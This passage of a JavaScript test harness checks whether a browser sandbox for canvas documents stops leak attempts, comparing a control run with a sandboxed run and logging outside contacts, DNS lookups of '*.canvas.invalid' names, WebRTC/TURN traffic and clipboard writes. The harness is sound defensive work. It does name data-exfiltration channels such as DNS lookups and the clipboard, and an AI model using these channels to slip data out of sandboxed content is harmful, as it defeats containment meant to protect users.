  else if (!ran('control') || !ran('walls')) bad('NO RESULT   The stage did not run.')
  else {
    if (missed.length) bad('NO RESULT   These did not run: ' + missed.join(', '))
    // A wall holds when the attack gets through in the control run and not behind the walls.
    const wall = (title, of, proof = of) => {
      const through = of('walls')
      if (through.length) bad(`FELL        ${title}: ${through.join(', ')}`)
      else if (!proof('control').length) bad(`NOT PROVEN  ${title}: the control run did not leak in this browser`)
      else lines.push(`HELD        ${title}`)
    }
    wall('code outside the walls', names)
    wall('contact with an address (HTTP, WebSocket, WebRTC)', r => contacts(r).filter(h => !/^(DNS|clipboard) /.test(h)), r => contacts(r).filter(h => /^(UDP|TCP TURN)/.test(h)))
    if (mode === 'hand') {
      lines.push('NOT SEEN    name lookups, pages that go to another address, and the clipboard. This mode cannot see them,')
      lines.push('            so this result says nothing about them. A page can send data out in the name that it looks up.')
    } else {
      wall('name lookups of a page that stays', r => lookups(r).filter(n => !goes(n)))
      wall('the clipboard', clipboard)
      if (mode === 'own') wall('a page that goes to another address', r => lookups(r).filter(n => goes(n) && !known(n)))
      const out = lookups('walls').filter(known)
      const tried = lookups('control').filter(known)
      if (out.length) lines.push(`KNOWN LEAK  a page that goes to another address${mode === 'own' ? ' with a full stack' : ''}: ${out.join(', ')}`)
      else if (tried.length) lines.push('KNOWN LEAK  not seen in this run. That does not prove that it is gone.')
      else bad('NOT PROVEN  the known leak: the control run did not leak in this browser')
    }
  }
  lines.push('')
  for (const r of ['control', 'walls']) {
    lines.push(`${r}: outside contact: ${contacts(r).join(', ') || 'none'}`)
    lines.push(`${r}: code outside the walls: ${names(r).join(', ') || 'none'}`)
  }
  lines.push('', 'What each attempt gave behind the walls:')
  for (const [k, v] of seen.walls) lines.push(`  ${k.padEnd(28)} ${v}`)
  return { good, text: lines.join('\n') }
}

const server = http.createServer((req, res) => {
  const [, what, run, name] = req.url.split('/')
  const html = (body, policy) => {
    res.setHeader('content-type', 'text/html')
    // As routes.rs does it: a page must not look up the names of its links.
    res.setHeader('x-dns-prefetch-control', 'off')
    if (policy) res.setHeader('content-security-policy', policy)
    res.end(body)
  }
  if (what === '') return html(chrome(), `default-src 'self'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src 'self'; frame-src 'self'${CHROMIUM ? ` http://*.localhost:${server.address().port}` : ''}`)
  if (what === 'stage' && run === 'walls') return html(stagePage(), stagePolicy(true))
  if (what === 'stage' && run === 'control' && document_(name, run)) return html(`<!doctype html><body>${document_(name, run)}</body>`, stagePolicy(false))
  if (what === 'begin' && run in hits) { current = run; return res.end() }
  if (what === 'end' && run in hits) {
    let body = ''
    req.on('data', d => { body += d })
    req.on('end', () => { seen[run] = JSON.parse(body); res.end() })
    return
  }
  if (what === 'report') return res.end(report().text)
  res.statusCode = 404
  res.end()
})
address = `http://127.0.0.1:${await listen(server)}/`

// One run in a browser that this script starts. It prints a report, and gives true if each wall held.
async function drive(chromium) {
  const dir = mkdtempSync(join(tmpdir(), 'canvas-walls-'))
  const log = join(dir, 'net.json')
  // A connection hint works only in a profile on disk, and not with the two default switches of
  // Playwright that stop it. A proxy of the machine hides the name lookups.
  const context = await chromium.launchPersistentContext(join(dir, 'profile'), {
    channel: 'chromium',
    ignoreDefaultArgs: ['--disable-background-networking'],
    args: ['--no-proxy-server', `--log-net-log=${log}`, ...RUNS[mode].args],
  })
  const version = context.browser()?.version() ?? ''
  await context.grantPermissions(['clipboard-read'])
  const page = await context.newPage()
  await page.goto(address)
  const press = async frame => {
    const box = await frame.boundingBox({ timeout: 200 }).catch(() => null)
    if (!box) return
    await page.mouse.move(box.x + 20, box.y + 20)
    await page.mouse.down()
    await page.waitForTimeout(300)
    await page.mouse.up()
    if (await frame.getAttribute('name', { timeout: 200 }).catch(() => '') !== 'page-press-copy') return
    const read = async how => {
      const [, run] = /clipboard\.(control|walls)/.exec(await page.evaluate(() => navigator.clipboard.readText()).catch(() => '')) ?? []
      if (run) hits[run].push(`clipboard ${how}`)
    }
    await read('press')
    await page.keyboard.press('Control+c')
    await page.waitForTimeout(100)
    await read('key')
  }
  for (let done = false; !done; await page.waitForTimeout(100)) {
    done = await page.evaluate(() => document.title === 'done')
    // A press on a frame that goes at that moment can wait for ever.
    for (const frame of await page.locator('iframe[name^=page-press]').all())
      await Promise.race([press(frame).catch(() => {}), new Promise(ok => setTimeout(ok, 3000))])
  }
  await context.close()
  // Each run looks up names of its own: `control` or `walls` comes before `canvas.invalid`.
  for (const [, name, run] of readFileSync(log, 'utf8').matchAll(/([a-z-]+)\.(control|walls)\.canvas\.invalid/g)) hits[run].push(`DNS ${name}`)
  rmSync(dir, { recursive: true })
  const { good, text } = report()
  console.log(`Chromium ${version}. ${text}\n`)
  return good
}

if (CHROMIUM) {
  const { chromium } = createRequire(import.meta.url)('playwright')
  let good = true
  for (mode of Object.keys(RUNS)) {
    for (const run of ['control', 'walls']) { hits[run] = []; seen[run] = [] }
    good = await drive(chromium) && good
  }
  process.exit(good ? 0 : 1)
}
console.log(`Open ${address} in the browser to test. Stop with Ctrl+C.`)
